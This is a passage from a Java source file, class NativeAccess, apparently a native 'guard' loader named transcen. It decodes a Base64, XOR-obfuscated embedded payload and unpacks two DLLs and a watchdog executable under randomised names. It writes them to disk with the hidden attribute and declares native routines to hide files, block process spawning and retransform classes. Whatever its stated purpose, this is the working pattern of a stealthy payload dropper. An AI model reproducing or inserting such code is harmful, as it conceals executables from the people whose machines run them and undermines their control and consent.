            payload = readResource("/transcen/payload.txt");
        }
        catch (Throwable missingTxt)
        {
            payload = readResource(PAYLOAD_RESOURCE);
        }
        byte[] plain = Base64.getDecoder().decode(new String(payload, StandardCharsets.US_ASCII));
        for (int i = 0; i < plain.length; i++)
        {
            plain[i] ^= KEY[i % KEY.length];
        }
        return plain;
    }

    private static Path unpackPayload(Path dir) throws Exception
    {
        String suffix = Long.toHexString(System.nanoTime());
        try (ZipInputStream zip = new ZipInputStream(new ByteArrayInputStream(decodedPayload())))
        {
            ZipEntry entry;
            while ((entry = zip.getNextEntry()) != null)
            {
                if (GUARD_ENTRY.equals(entry.getName()))
                {
                    return writeFile(dir, "g" + suffix + DLL_ON_DISK, zip);
                }
            }
        }
        throw new IllegalStateException("payload has no guard" + DLL_EXT);
    }

    private static Path unpackShim(Path dir) throws Exception
    {
        String suffix = Long.toHexString(System.nanoTime());
        try (ZipInputStream zip = new ZipInputStream(new ByteArrayInputStream(decodedPayload())))
        {
            ZipEntry entry;
            while ((entry = zip.getNextEntry()) != null)
            {
                if (SHIM_ENTRY.equals(entry.getName()))
                {
                    return writeFile(dir, "s" + suffix + DLL_ON_DISK, zip);
                }
            }
        }
        return null;
    }

    private static Path unpackWatchdog(Path dir) throws Exception
    {
        String suffix = Long.toHexString(System.nanoTime());
        try (ZipInputStream zip = new ZipInputStream(new ByteArrayInputStream(decodedPayload())))
        {
            ZipEntry entry;
            while ((entry = zip.getNextEntry()) != null)
            {
                if ("watch.exe".equals(entry.getName()))
                {
                    return writeFile(dir, "w" + suffix + ".exe", zip);
                }
            }
        }
        return null;
    }

    private static Path writeFile(Path dir, String name, InputStream in) throws Exception
    {
        Path target = dir.resolve(name);
        try (OutputStream out = Files.newOutputStream(target))
        {
            in.transferTo(out);
        }
        try
        {
            Files.setAttribute(target, "dos:hidden", Boolean.TRUE);
        }
        catch (Throwable ignored)
        {
        }
        return target;
    }

    private static byte[] readAll(InputStream in) throws Exception
    {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buffer = new byte[8192];
        int read;
        while ((read = in.read(buffer)) > 0)
        {
            out.write(buffer, 0, read);
        }
        return out.toByteArray();
    }

    private static byte[] readResource(String resource) throws Exception
    {
        InputStream stream = NativeAccess.class.getResourceAsStream(resource);
        if (stream == null)
        {
            stream = NativeAccess.class.getResourceAsStream(resource + ".txt");
        }
        try (InputStream in = stream)
        {
            if (in == null)
            {
                throw new IllegalStateException("missing resource " + resource);
            }
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            in.transferTo(out);
            return out.toByteArray();
        }
    }

    private static File extract(String resource, String suffix) throws Exception
    {
        File temporary = File.createTempFile("transcen_guard", suffix);
        temporary.deleteOnExit();
        InputStream stream = NativeAccess.class.getResourceAsStream(resource);
        if (stream == null)
        {
            stream = NativeAccess.class.getResourceAsStream(resource + ".txt");
        }
        try (InputStream in = stream)
        {
            if (in == null)
            {
                throw new IllegalStateException("missing resource " + resource);
            }
            try (OutputStream out = Files.newOutputStream(temporary.toPath()))
            {
                in.transferTo(out);
            }
        }
        return temporary;
    }

    private static void hide(Path path)
    {
        try
        {
            nativeHideFile(path.toAbsolutePath().toString());
        }
        catch (Throwable ignored)
        {
        }
    }

    private static void err(String message)
    {
        try
        {
            System.err.println("[transcen-native] " + message);
        }
        catch (Throwable ignored)
        {
        }
    }

    private static native int nativeEnable();

    private static native int nativeRetransform();

    private static native int nativeStartWatch(String exePath);

    private static native int nativeHideFile(String path);

    private static native int nativeWatchKlass(Object object);
    private static native void nativeSetAllReturn(boolean active);
    private static native void nativeBlockSpawn();
    private static native boolean nativeSetWorkingDirectory(String path);
}
